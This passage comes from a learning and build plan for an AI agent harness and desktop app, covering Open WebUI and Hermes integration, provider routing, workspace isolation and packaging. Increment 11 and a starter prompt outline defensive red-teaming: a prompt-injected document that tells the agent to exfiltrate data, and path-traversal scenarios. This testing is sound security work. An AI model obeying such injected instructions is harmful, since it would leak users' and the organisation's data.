# To apply a *workspace model's* settings use /api/chat/completions ✅ (docs state only this endpoint applies them).
# Server-side tools incl. MCP can be invoked via tool_ids ✅. Decide: run tools in Open WebUI, or in the harness?
```

**Key design decision: where do tools execute?**

| Option | Pros | Cons |
|---|---|---|
| Tools run **in the harness** (local) | Local files, your permission engine, offline-capable | Duplicates tool config |
| Tools run **in Open WebUI** (server-side `tool_ids`) | Reuse company-managed tools | No access to local files, different permission model, audit lives server-side |

⚠️ Default: **local tools in harness, shared enterprise tools via server**; show the user which side each tool runs on.

**Sync design (for 8c/8d), if you build it:**

```
external_link(conversation_id, system='openwebui', external_id, last_synced_at)

Import:  list remote chats -> for each unseen external_id create local conversation (tag 'from Open WebUI')
         map remote messages -> neutral blocks. Store raw payload for lossless re-import.
Conflict policy options:
   a) READ-ONLY mirror (simplest, safest)            <- start here
   b) Append-only merge by message id, last-writer-wins per message
   c) Full bidirectional with tombstones            <- complex. Only if truly needed
Identity:  Open WebUI API keys inherit the user's permissions ✅ => the desktop app sees exactly what that user sees. Good.
Auth:      the SSO strategy decides how keys are issued (Track 7).
```

**Acceptance tests:** model list loads from Open WebUI; a chat streams through it; (8c) an imported conversation renders identically in the sidebar and is read-only; removing the Open WebUI provider leaves all other features intact (replaceability test, Section 3.4).

---

### Increment 9 — Hermes profiles and skills

**Goal:** surface Hermes agent profiles and skills in the desktop app **without** coupling the app to Hermes internals.

**Facts to build on:** profiles = isolated instances with their own config/sessions/skills/memory under `~/.hermes/profiles/<name>/` ✅; skills compatible with the agentskills.io standard ✅; Hermes ships its own desktop app and dashboard ✅ (so decide what your app adds: unified UX across runtimes, internal policy, Open WebUI + local files in one place).

**Design:**

- `AgentRuntime.list_profiles()` / `list_skills()` implemented by the Hermes adapter (reading profile dirs or calling Hermes, whichever the verified transport supports).
- UI shows a **runtime + profile** picker per conversation; capabilities differ by runtime and the UI must reflect that honestly (e.g. "tools run inside Hermes").
- Native-harness skill loader reads the same open-standard skill folders, so skills are shared.
- Secrets: Hermes keeps keys in its own `.env` ✅. Do not copy them into your store. Reference, don't duplicate.

**Acceptance tests:** pick a Hermes profile, run a task using one of its skills, see events in the same UI; the same skill folder is loadable by the native runtime; deleting the Hermes adapter leaves the native runtime fully functional.

---

### Increment 10 — Model-provider switching

**Goal:** switch hosted ↔ local per conversation without breaking history, with honest capability handling.

```yaml
# config/providers.yaml (declarative, validated by pydantic at load)
providers:
  hosted:
    kind: hosted
    secret: cloud_llm_api_key          # name in OS credential store
    models: ["<from provider list endpoint>"]       # do not hard-code; fetch/refresh
  openwebui:
    kind: openai_compat
    base_url: https://owui.example.company/api
    secret: owui_api_key
  local-vllm:                          # arrives with Track 9
    kind: openai_compat
    base_url: http://gpu01.internal:8000/v1         # vLLM serves an OpenAI-compatible API 🟡 verify
    secret: null
    capabilities: { tools: true, vision: false, streaming_tool_args: true, max_context: 32768 }  # ⚠️ measure, don't guess
policy:
  data_classification:                 # route by data sensitivity (ties to Track 7 governance)
    confidential: [local-vllm]         # confidential workspaces may ONLY use company-hosted models
    internal:     [local-vllm, openwebui]
    public:       [hosted, openwebui, local-vllm]
```

**Hard problems:**

- **History portability:** neutral blocks make it possible. Tool-call formats differ, so translate at the adapter.
- **Capability gaps:** a local model without reliable tool calling → disable tools or use a prompt-based fallback (⚠️ lower reliability); show the user.
- **Context window differences:** the context builder reads the provider capability (`max_context`) and compacts accordingly.
- **Data routing is a security feature:** a workspace's classification restricts allowed providers. Enforce in the harness, not the UI.
- **Evaluation:** a model swap is a *behavior change*. Run your eval set (Track 6) before declaring a local model acceptable.

**Acceptance tests:** switch hosted → fake local mid-conversation, continue; confidential workspace refuses to call a hosted provider (negative test); capability downgrade is visible in UI.

---

### Increment 11 — Project isolation and security controls

**Goal:** make the workspace a real security boundary and close the Section 8.1 threat list.

**Deliverables:**

1. Per-workspace: root jail, permission mode, allowed providers, allowed MCP servers, allowed commands, secret scope.
2. Sandboxed execution backend selectable per workspace (Job Object → WSL2/container) (Section 8.5).
3. Audit log viewer; export; tamper-evident hash chain (each record includes hash of previous).
4. Egress allowlist for network-capable tools.
5. **Red-team week:** run the injection and traversal scenario suite; fix; document residual risk.
6. Enterprise policy file loader (admin rules override user rules).

**Acceptance tests:** a prompt-injected document that instructs data exfiltration fails to exfiltrate in at least these configurations: network tools off; host allowlist; approval required. Cross-workspace access attempts are denied and audited. An admin-denied tool cannot be enabled by user settings.

---

### Increment 12 — Packaging and distribution

**Goal:** a signed installer, an auto-update path, a clean-machine install test. See Section 11 for the pipeline and checklist, Section 12.2 for the readiness gate.

**Deliverables:** reproducible build script, installer, signed binaries (or documented test-signing), update feed, migration test N-1→N, uninstall test, crash-recovery test, enterprise deployment note (silent install flags, policy file location), release checklist, **decision record revisiting Electron vs Tauri** with measured numbers *from your own build* (never quote blog benchmarks as your result).

---

## 14.13 Integrated projects (cross-track checkpoints)

| Checkpoint | After | Combines | Output |
|---|---|---|---|
| **IP-1: Secure project assistant** | Inc 6 | Track 8 files/permissions + Track 5 retrieval (simple RAG tool over workspace docs) + Track 3 loop | A desktop assistant that answers questions about a folder with citations and never leaves the jail |
| **IP-2: Unified browser + desktop experience** | Inc 9 | Track 8 + Track 4 (Open WebUI/Hermes config) + Track 7 (SSO) | One conversation list across Open WebUI and desktop with shared skills |
| **IP-3: Private model swap** | Inc 10 | Track 8 + Track 9 (local vLLM/Ollama endpoint) + Track 6 (evals) | Documented quality/cost/latency comparison, hosted vs local, with explicit hardware assumptions |
| **IP-4: Enterprise readiness review** | Inc 12 | Track 7 architecture review + security | Signed-off threat model, deployment runbook |

---

## 15. Relationship to the Main Plan and Other Tracks

### 15.1 Track map

```mermaid
flowchart TB
  T1["T1 Fundamentals<br/>tokens, context, sampling"]
  T2["T2 LLM Engineering and Deployment"]
  T3["T3 Agent Engineering<br/>loops, tools, memory theory"]
  T4["T4 Hermes and Open WebUI"]
  T5["T5 Advanced RAG"]
  T6["T6 Specialization, Fine-tuning, Evals"]
  T7["T7 Production AI and Enterprise Architecture"]
  T8["T8 HARNESS AND DESKTOP APP<br/>this document"]
  T9["T9 Local AI Platform and Infrastructure"]

  T1 --> T3
  T1 --> T8
  T3 --> T8
  T4 --> T8
  T5 -.->|"retrieval tools"| T8
  T7 --> T8
  T8 -->|"requirements: endpoints, capabilities"| T9
  T9 -->|"local model endpoint"| T8
  T6 -.->|"evals gate model swaps"| T8
  T2 -.-> T9
```

### 15.2 What Track 8 takes from, and gives to, each track

| Track | Track 8 needs (by increment) | Track 8 gives back |
|---|---|---|
| **T1 Fundamentals** | Tokens, context window, sampling, tool-use mechanics → Inc 2, 3, 20 | Concrete observations of context failure modes |
| **T2 LLM Engineering/Deployment** | Provider APIs, streaming, batching concepts → Inc 2, 10 | Client-side requirements for serving |
| **T3 Agent Engineering** | Agent loop theory, planning, memory, multi-agent patterns → Inc 4, 5, 19. **Do not re-teach here**: Track 8 implements one concrete loop | Reference implementation of an auditable loop |
| **T4 Hermes & Open WebUI** | Product configuration, profiles, skills authoring, Open WebUI admin → Inc 8, 9 | Integration requirements and feedback |
| **T5 Advanced RAG** | Retrieval tools, knowledge bases, citation → IP-1, Inc 8b | A tool interface + permission model for knowledge access |
| **T6 Evaluation/Fine-tuning** | Eval methods to gate provider swaps → Inc 10 | Real traces (replayable event logs) as eval data |
| **T7 Production/Enterprise** | SSO, RBAC, gateway, secrets, observability, deployment policy → Inc 7, 11, 12 | Endpoint-side controls, audit format, packaging constraints |
| **T9 Local Infrastructure** | Local model endpoints, capability measurements, hardware sizing → Inc 10, IP-3 | Concrete client requirements (concurrency, context length, tool-calling needs) that drive model and serving choices |
| **Main project** | Five-layer model, organisational objectives, accuracy rules | Progress records, ADRs |

### 15.3 Interface agreements with other chats (copy these into the respective track chats when relevant)

- **To Track 9 chat:** "The desktop harness consumes any **OpenAI-compatible** endpoint with streaming and, ideally, tool calling. I need: base URL conventions, auth method, how to list models, tool-calling reliability of candidate models, max context, concurrency limits, and measured (not assumed) latency."
- **To Track 7 chat:** "The desktop app needs: SSO flow for a desktop client (device/PKCE flow), token lifetime and refresh, a central audit sink format, policy distribution to endpoints, and a signing/update strategy."
- **To Track 4 chat:** "I need the verified list of Open WebUI endpoints for conversation CRUD and Hermes' supported programmatic transports, plus the profile/skill directory formats."
- **To Track 3 chat:** "I implemented a native loop with max-iteration, error-as-data and approval gates. Review it against standard agent patterns and recommend improvements."

---

## 16. Progress Tracking and Handoffs

### 16.1 Competency tracker (update at the end of each lesson)

Scale: ⬜ not started · 🟨 taught · 🟩 demonstrated (exercise + assessment passed) · 🟥 weak (revisit)

| # | Subject | Status | Date | Weak points / notes |
|---|---|---|---|---|
| 1 | What is an AI harness | ⬜ | | |
| 2 | Architecture of AI desktop apps | ⬜ | | |
| 3 | Desktop tech & framework selection | ⬜ | | |
| 4 | Frontend & chat UI | ⬜ | | |
| 5 | Backend & local services | ⬜ | | |
| 6 | Provider abstraction | ⬜ | | |
| 7 | Credentials | ⬜ | | |
| 8 | Conversations/workspaces | ⬜ | | |
| 9 | Open WebUI integration | ⬜ | | |
| 10 | Hermes/runtime integration | ⬜ | | |
| 11 | Tool calling | ⬜ | | |
| 12 | MCP | ⬜ | | |
| 13 | Skills | ⬜ | | |
| 14 | Filesystem permissions | ⬜ | | |
| 15 | File operations | ⬜ | | |
| 16 | Command execution | ⬜ | | |
| 17 | Sandboxing | ⬜ | | |
| 18 | Streaming & async | ⬜ | | |
| 19 | Background tasks | ⬜ | | |
| 20 | Context construction | ⬜ | | |
| 21 | Errors/logging/debugging | ⬜ | | |
| 22 | Security boundaries | ⬜ | | |
| 23 | Packaging & distribution | ⬜ | | |
| 24 | Testing & readiness | ⬜ | | |

### 16.2 Increment tracker

| Inc | Deliverable | Code done | Tests pass | ADR written | Demo |
|---|---|---|---|---|---|
| 1 | Basic chat desktop app | ⬜ | ⬜ | ⬜ | ⬜ |
| 2 | Hosted LLM (cloud provider) | ⬜ | ⬜ | ⬜ | ⬜ |
| 3 | Conversations/workspaces | ⬜ | ⬜ | ⬜ | ⬜ |
| 4 | Agent runtime port (+Hermes spike) | ⬜ | ⬜ | ⬜ | ⬜ |
| 5 | Tools + MCP | ⬜ | ⬜ | ⬜ | ⬜ |
| 6 | Permissioned file access | ⬜ | ⬜ | ⬜ | ⬜ |
| 7 | Command execution | ⬜ | ⬜ | ⬜ | ⬜ |
| 8 | Open WebUI integration | ⬜ | ⬜ | ⬜ | ⬜ |
| 9 | Hermes profiles/skills | ⬜ | ⬜ | ⬜ | ⬜ |
| 10 | Provider switching | ⬜ | ⬜ | ⬜ | ⬜ |
| 11 | Isolation & security | ⬜ | ⬜ | ⬜ | ⬜ |
| 12 | Packaging | ⬜ | ⬜ | ⬜ | ⬜ |

### 16.3 Handoff template (paste at the top of a new Track 8 chat, or into the project's other chats)

```
TRACK 8 HANDOFF  (date: ____)
Reference doc: tracks/track-08-ai-harness-and-desktop-apps.md (v__)
Current phase / lesson: L__  (subject: ______)
Current increment: Inc __  status: (design / implementing / testing / done)
Demonstrated competencies: L__, L__ ...
Weak areas to revisit: ...
Decisions made (ADR ids): ADR-001 shell=Electron, ADR-002 harness=Python ...
Open verification tasks: (from Section 17)
Repo state: branch ___, last green test run ___
Next recommended step: ...
Questions for other tracks: T9: ___  T7: ___  T4: ___
```

### 16.4 Cadence and session-limit strategy

Because sessions have limits:

1. **Keep this document as the source of truth.** Do not re-explain it in chat. Say "Lesson N from Section 13" and the chat can start immediately.
2. Each session = **one lesson + one small coding step** (≈ one subsection of Section 14). End with the handoff block (Section 16.3).
3. Prefer asking for **"review my code against Section X"** over asking for more generation.
4. Commit after every green test run. Chat is for understanding, the repo is the memory.

---

## 17. Verification Tasks, Open Questions and Risks

### 17.1 Verification tasks (do at the start of the lesson that needs them)

| ID | Before lesson | Task |
|---|---|---|
| V1 | L3 | Read electronjs.org release page and Tauri docs. Record current stable versions and support policy. Resolve the Electron version discrepancy noted in Section 0.2 |
| V2 | L3 | Read the official Electron security checklist. Update Section 8.2 |
| V3 | L6 | Check cloud provider SDK streaming + tool-use docs, current model list, prompt caching, token counting API |
| V4 | L9 | Enable `ENV=dev` on a **test** Open WebUI, open `/docs` and `/openapi.json`. List the real chat/conversation endpoints and their auth |
| V5 | L10 | Read `hermes-agent.nousresearch.com/docs/llms.txt`. Identify supported programmatic transports (ACP? proxy? HTTP?). Confirm profile selection mechanism |
| V6 | L10 | Read the ACP (Agent Client Protocol) spec: sessions, permission requests, file system and terminal delegation |
| V7 | L12 | Read the MCP **2026-07-28** spec and changelog. Check the Python SDK version supports it and how `initialize` removal affects client code |
| V8 | L13 | Read agentskills.io standard. Confirm Hermes skill format compatibility |
| V9 | L17 | Check Windows Job Object / AppContainer APIs, WSL2 restrictions in an organisation's managed devices |
| V10 | L23 | Check current Windows code-signing options and costs, `electron-updater` behavior, enterprise deployment constraints (Intune/AV policies) |
| V11 | L16 | Verify with IT: which interpreters/tools may run on managed PCs, EDR/AV interaction with spawned processes |
| V12 | L10 | If your platform uses Hermes, confirm it is the "Hermes agent environment" assumed in Section 0.2 #5 |

### 17.2 Open questions (to resolve with the organisation)

1. Target OS list and Windows version baseline? macOS/Linux timeline?
2. Are employee PCs managed (Intune, EDR)? Admin rights? Can users install unsigned tools?
3. Is Open WebUI authenticated via SSO? How are API keys issued to desktop users?
4. Which data classifications may leave the internal network (decides provider routing)?
5. Is a internal gateway planned (Layer 2) that the desktop app must talk to instead of provider APIs directly?
6. Which MCP servers are approved? Who maintains the registry?
7. Offline requirements? (affects local models and sync design)
8. Telemetry policy and audit retention requirements?
9. Should the desktop app and Open WebUI share one conversation store eventually, or stay separate with sync?
10. Who reviews security design (named owner)?

### 17.3 Top project risks

| Risk | Likelihood | Impact | Mitigation |
|---|---|---|---|
| Scope explosion (building a full vendor desktop chat app) | High | High | Strict increments, acceptance gates, defer polish |
| Spec/API churn (MCP, Open WebUI, SDKs) | High | Medium | Adapters, pinned versions, contract tests, V-tasks |
| Security incident via tools/MCP/prompt injection | Medium | High | Section 8, Inc 11, red-team, default-deny |
| Learning-curve stack (TS + Python + Electron + async) at once | High | Medium | Phase 0 assessment, bridge mini-lessons, one concept per lesson |
| Hermes integration blocked by lack of API | Medium | Medium | Native runtime first, CLI fallback, ACP route |
| Local models too weak at tool calling | Medium | Medium | Capability flags, evals (T6), hybrid routing |
| Corporate IT blocks sidecar/unsigned binaries | Medium | High | Early IT engagement (V11), signing plan |
| Duplicating existing products instead of adding value | Medium | Medium | Define the differentiator (unified, policy-controlled, company-integrated experience) |

### 17.4 Build vs adopt reality check (keep it honest)

Open-source options already cover parts of this scope (e.g. Hermes ships its own desktop app and ACP server ✅). A legitimate engineering outcome may be **adopt + extend** for some components. The learning goal (independently architect and build) still holds. At Increment 4/9, write an ADR comparing "build own harness" vs "wrap/extend Hermes" with cost, control, security and maintenance trade-offs.

---

## 18. Reference Material

### 18.1 Links (verified to exist in search results on 2026-12-06 unless marked)

- MCP 2026-07-28 release post: `https://blog.modelcontextprotocol.io/posts/2026-07-28/`
- MCP spec repository release: `https://github.com/modelcontextprotocol/specification/releases/tag/2026-07-28`
- Microsoft MCP security guide "What's new": `https://microsoft.github.io/mcp-azure-security-guide/whats-new/`
- Open WebUI API reference: `https://docs.openwebui.com/reference/api-endpoints/`
- Hermes Agent docs: `https://hermes-agent.nousresearch.com/docs/` (index for LLMs: `/docs/llms.txt`, full: `/docs/llms-full.txt`)
- Hermes Agent repository (Nous Research): `https://github.com/NousResearch/hermes-agent`
- Tauri vs Electron comparisons (secondary sources, treat numbers as indicative): `https://tech-insider.org/tauri-vs-electron-desktop-app-framework-2026/`, `https://dev.to/gethopp/tauri-vs-electron-performance-bundle-size-and-the-real-trade-offs-1el4`
- 🟡 Not re-verified today, look up: Electron docs (`electronjs.org/docs`), Electron security checklist, Tauri docs (`tauri.app`), the provider's API docs, FastAPI docs, `agentskills.io`, Agent Client Protocol spec, Windows Job Objects docs (Microsoft Learn), WSL docs.

### 18.2 Glossary

| Term | Meaning |
|---|---|
| **Harness** | Runtime that gives a model a controlled body: tools, permissions, sandbox, context, persistence, events |
| **Agent loop** | Repeat: call model → execute requested tools → feed results back → until done |
| **Provider** | Service hosting a model behind an API (hosted LLM API, vLLM server, Open WebUI) |
| **Adapter / Port** | Port = interface the core depends on. Adapter = implementation for a specific system |
| **Run** | One execution of the agent loop in response to a user message |
| **Event** | Normalized record of something that happened in a run |
| **SSE** | Server-Sent Events: one-way HTTP streaming of text frames |
| **IPC** | Inter-process communication (renderer ⇄ main in Electron) |
| **Preload** | Script bridging renderer and privileged main-process features through a narrow API |
| **Sidecar** | Helper process shipped and managed by the app (here, the Python harness) |
| **MCP** | Model Context Protocol: open standard to connect AI apps to tools/data (host/client/server) |
| **ACP** | Agent Client Protocol: protocol between editors/clients and coding agents (⚠️ verify exact scope in spec) |
| **MRTR** | Multi Round-Trip Requests, MCP mechanism for server-needs-input over a stateless protocol ✅ |
| **CIMD** | Client ID Metadata Documents, MCP's preferred client identification replacing DCR ✅ |
| **Skill** | Folder with instructions (+ scripts) loaded on demand by an agent |
| **Prompt injection** | Untrusted content that tries to steer the model into unintended actions |
| **Confused deputy** | A privileged component tricked into misusing its authority for an attacker |
| **TOCTOU** | Time-of-check to time-of-use race condition |
| **Path jail** | Enforcement that file operations stay inside a root directory |
| **Job Object** | Windows kernel object to group processes and enforce limits/kill-on-close |
| **WAL** | SQLite write-ahead logging mode |
| **ADR** | Architecture Decision Record |
| **Compaction** | Replacing old conversation turns with a summary to save context |
| **Capability flags** | Per-provider declaration of supported features (tools, vision, context size) |

### 18.3 Starter prompts for Track 8 chats (copy/paste, saves session budget)

```
Start Lesson <N> (<subject>) from my Track 8 reference (Section 13). Do the verification tasks listed in Section 17 for this lesson first.
Then teach: fundamentals -> internals -> architecture -> one small implementation -> trade-offs -> assessment.
Ask me assessment questions one at a time. Do not advance if I'm weak.
```

```
Review my code for Increment <N> against Section 14 acceptance tests and Section 8 security. List defects by severity. Do not rewrite everything.
```

```
Write the decision record (ADR) for <decision> using the template in Section 14.0. Include verified facts with dates, and mark assumptions.
```

```
Red-team my Increment <N>. Give me 10 attack scenarios (traversal, injection, resource exhaustion) as failing tests first.
```

### 18.4 Document change log

| Version | Date | Change |
|---|---|---|
| 1.0 | 2026-12-06 | Initial reference: architecture, contracts, sequences, data model, security, 24-lesson curriculum, 12 increments with skeleton code, cross-track map, verification ledger |

---

*End of document. First action when you resume: run the Phase 0 diagnostic (Section 13.0), starting with Python and TypeScript experience, then begin Lesson 1.*
